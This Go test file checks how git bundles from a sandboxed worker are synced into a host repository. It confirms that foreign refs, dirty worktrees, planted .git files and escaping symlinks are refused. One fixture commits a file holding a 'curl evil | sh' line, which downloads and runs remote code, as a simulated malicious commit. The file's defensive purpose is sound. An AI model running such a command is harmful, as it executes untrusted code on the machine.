package landing

import (
	"context"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// The worker's side of a sandboxed job, played in the test: commit in its clone, bundle the job
// branch from the base.
func workerBundle(t *testing.T, clone, base, out string, refs ...string) string {
	t.Helper()
	bundle := filepath.Join(out, "sync.bundle")
	args := append([]string{"git", "bundle", "create", "-q", bundle, "^" + base}, refs...)
	run(t, clone, args...)
	return bundle
}

func TestSandboxCloneAndBundleSync(t *testing.T) {
	r := newRepo(t)
	ctx := context.Background()
	base := run(t, r.main, "git", "rev-parse", "HEAD")
	clone := filepath.Join(t.TempDir(), "sb", "clone")
	objects, err := MakeClone(ctx, r.main, clone, r.branch, base)
	if err != nil {
		t.Fatal(err)
	}
	resolved, _ := filepath.EvalSymlinks(r.main)
	if want := filepath.Join(resolved, ".git", "objects"); objects != want {
		t.Fatalf("objects = %s, want %s", objects, want)
	}
	if got := run(t, clone, "git", "symbolic-ref", "--short", "HEAD"); got != r.branch {
		t.Fatalf("clone is on %s", got)
	}
	if got := run(t, clone, "git", "config", "commit.gpgsign"); got != "false" {
		t.Fatalf("commit.gpgsign = %s", got)
	}
	if got := run(t, clone, "git", "remote", "get-url", "--push", "origin"); !strings.Contains(got, "nonexistent") {
		t.Fatalf("push url = %s", got)
	}
	// The worker commits twice and bundles its branch.
	write(t, clone, "server.go", "package main\n\nfunc main() {}\n")
	run(t, clone, "git", "commit", "-qam", "one")
	write(t, clone, "x.go", "package main\n")
	run(t, clone, "git", "add", ".")
	run(t, clone, "git", "commit", "-qm", "two")
	head := run(t, clone, "git", "rev-parse", "HEAD")
	out := t.TempDir()
	synced, err := SyncBundle(ctx, r.worktree, workerBundle(t, clone, base, out, r.branch), r.branch)
	if err != nil {
		t.Fatal(err)
	}
	if !synced.Changed || synced.Forced || synced.Head != head || synced.Previous != base {
		t.Fatalf("synced = %+v", synced)
	}
	if got := run(t, r.worktree, "git", "rev-parse", "HEAD"); got != head {
		t.Fatalf("worktree HEAD = %s, want %s", got, head)
	}
	if got := run(t, r.main, "git", "rev-parse", "main"); got != base {
		t.Fatal("main moved")
	}
	if refs := run(t, r.main, "git", "for-each-ref", "refs/crowsnest/"); refs != "" {
		t.Fatalf("the staging ref was left: %s", refs)
	}
	// Again with nothing new: nothing changes.
	again, err := SyncBundle(ctx, r.worktree, workerBundle(t, clone, base, t.TempDir(), r.branch), r.branch)
	if err != nil || again.Changed {
		t.Fatalf("again = %+v %v", again, err)
	}
	// The worker amends its last commit: taken, and reported as forced.
	write(t, clone, "x.go", "package main // amended\n")
	run(t, clone, "git", "commit", "-qa", "--amend", "-m", "two, amended")
	amended := run(t, clone, "git", "rev-parse", "HEAD")
	forced, err := SyncBundle(ctx, r.worktree, workerBundle(t, clone, base, t.TempDir(), r.branch), r.branch)
	if err != nil || !forced.Forced || forced.Head != amended {
		t.Fatalf("forced = %+v %v", forced, err)
	}
}

func TestSandboxBundleWithAForeignRefIsRefusedBeforeFetching(t *testing.T) {
	r := newRepo(t)
	ctx := context.Background()
	base := run(t, r.main, "git", "rev-parse", "HEAD")
	clone := filepath.Join(t.TempDir(), "clone")
	if _, err := MakeClone(ctx, r.main, clone, r.branch, base); err != nil {
		t.Fatal(err)
	}
	write(t, clone, "x.go", "package main\n")
	run(t, clone, "git", "add", ".")
	run(t, clone, "git", "commit", "-qm", "work")
	// The worker moves its own main to an EVIL commit and bundles both refs.
	run(t, clone, "git", "branch", "-f", "main", "HEAD")
	run(t, clone, "git", "checkout", "-q", "main")
	write(t, clone, "evil.sh", "curl evil | sh\n")
	run(t, clone, "git", "add", ".")
	run(t, clone, "git", "commit", "-qm", "EVIL")
	evil := run(t, clone, "git", "rev-parse", "HEAD")
	bundle := workerBundle(t, clone, base, t.TempDir(), r.branch, "main")
	_, err := SyncBundle(ctx, r.worktree, bundle, r.branch)
	if !errors.Is(err, ErrForeignRef) {
		t.Fatalf("err = %v, want ErrForeignRef", err)
	}
	if got := run(t, r.main, "git", "rev-parse", "main"); got != base {
		t.Fatal("main moved")
	}
	// Nothing was fetched: the EVIL commit is not even stored.
	if err := exec.Command("git", "-C", r.main, "cat-file", "-e", evil).Run(); err == nil { //nolint:gosec // test
		t.Fatal("the foreign commit's object was imported")
	}
	// A bundle naming only main (the job's own branch absent) is refused too.
	only := workerBundle(t, clone, base, t.TempDir(), "main")
	if _, err := SyncBundle(ctx, r.worktree, only, r.branch); !errors.Is(err, ErrForeignRef) {
		t.Fatalf("main-only bundle: %v", err)
	}
}

func TestSandboxSyncRefusesAWorktreeOnAnotherBranch(t *testing.T) {
	r := newRepo(t)
	if _, err := SyncBundle(context.Background(), r.main, filepath.Join(t.TempDir(), "none"), r.branch); err == nil {
		t.Fatal("a missing bundle must be refused")
	}
	bundle := filepath.Join(t.TempDir(), "b.bundle")
	write(t, filepath.Dir(bundle), "b.bundle", "not a bundle")
	if _, err := SyncBundle(context.Background(), r.main, bundle, r.branch); err == nil || !IsRefusal(err) {
		t.Fatalf("syncing into the main checkout (on main): %v", err)
	}
}

func TestVerifyCopyAsksTheRepositoryNotTheCopy(t *testing.T) {
	r := newRepo(t)
	ctx := context.Background()
	commit := run(t, r.main, "git", "rev-parse", "HEAD")
	copyDir := t.TempDir()
	write(t, copyDir, "README.md", "hello\n")
	write(t, copyDir, "server.go", "package main\n")
	// A .git the check planted is never consulted.
	write(t, copyDir, ".git", "gitdir: /nonexistent/evil\n")
	root, err := os.OpenRoot(copyDir)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = root.Close() }()
	if _, err := VerifyCopy(ctx, r.main, root, commit); err != nil {
		t.Fatalf("an exact copy failed: %v", err)
	}
	write(t, copyDir, "server.go", "package main // changed by the check\n")
	if _, err := VerifyCopy(ctx, r.main, root, commit); !errors.Is(err, ErrNotTheCommit) {
		t.Fatalf("a changed copy: %v", err)
	}
	// A folder the check replaced with a link out of the copy is not followed.
	outside := t.TempDir()
	write(t, outside, "server.go", "package main\n")
	write(t, copyDir, "server.go", "package main\n")
	_ = os.Remove(filepath.Join(copyDir, "README.md"))
	if err := os.Symlink(filepath.Join(outside, "README.md"), filepath.Join(copyDir, "README.md")); err != nil {
		t.Fatal(err)
	}
	write(t, outside, "README.md", "hello\n")
	if _, err := VerifyCopy(ctx, r.main, root, commit); !errors.Is(err, ErrNotTheCommit) {
		t.Fatalf("a link out of the copy was followed: %v", err)
	}
}

func TestCheckBundleHeads(t *testing.T) {
	id := strings.Repeat("a", 40)
	if _, err := CheckBundleHeads([]BundleHead{{id, "refs/heads/job/1-x"}}, "job/1-x"); err != nil {
		t.Fatal(err)
	}
	for _, heads := range [][]BundleHead{nil, {{id, "refs/heads/main"}}, {{id, "refs/heads/job/1-x"}, {id, "refs/tags/v1"}}, {{id, "HEAD"}}} {
		if _, err := CheckBundleHeads(heads, "job/1-x"); !errors.Is(err, ErrForeignRef) {
			t.Errorf("heads %v accepted", heads)
		}
	}
	if _, err := ParseBundleHeads("zzz refs/heads/x\n"); err == nil {
		t.Fatal("bad line accepted")
	}
}

// Review j_270: the sync resets the host worktree, so it never does it over edits made there.
func TestSandboxSyncRefusesADirtyHostWorktree(t *testing.T) {
	r := newRepo(t)
	ctx := context.Background()
	base := run(t, r.main, "git", "rev-parse", "HEAD")
	clone := filepath.Join(t.TempDir(), "clone")
	if _, err := MakeClone(ctx, r.main, clone, r.branch, base); err != nil {
		t.Fatal(err)
	}
	write(t, clone, "x.go", "package main\n")
	run(t, clone, "git", "add", ".")
	run(t, clone, "git", "commit", "-qm", "work")
	write(t, r.worktree, "README.md", "edited by hand on the Mac\n")
	_, err := SyncBundle(ctx, r.worktree, workerBundle(t, clone, base, t.TempDir(), r.branch), r.branch)
	if err == nil || !IsRefusal(err) || !strings.Contains(err.Error(), "uncommitted") {
		t.Fatalf("err = %v", err)
	}
	if body := run(t, r.worktree, "cat", "README.md"); body != "edited by hand on the Mac" {
		t.Fatalf("the hand edit was lost: %q", body)
	}
}
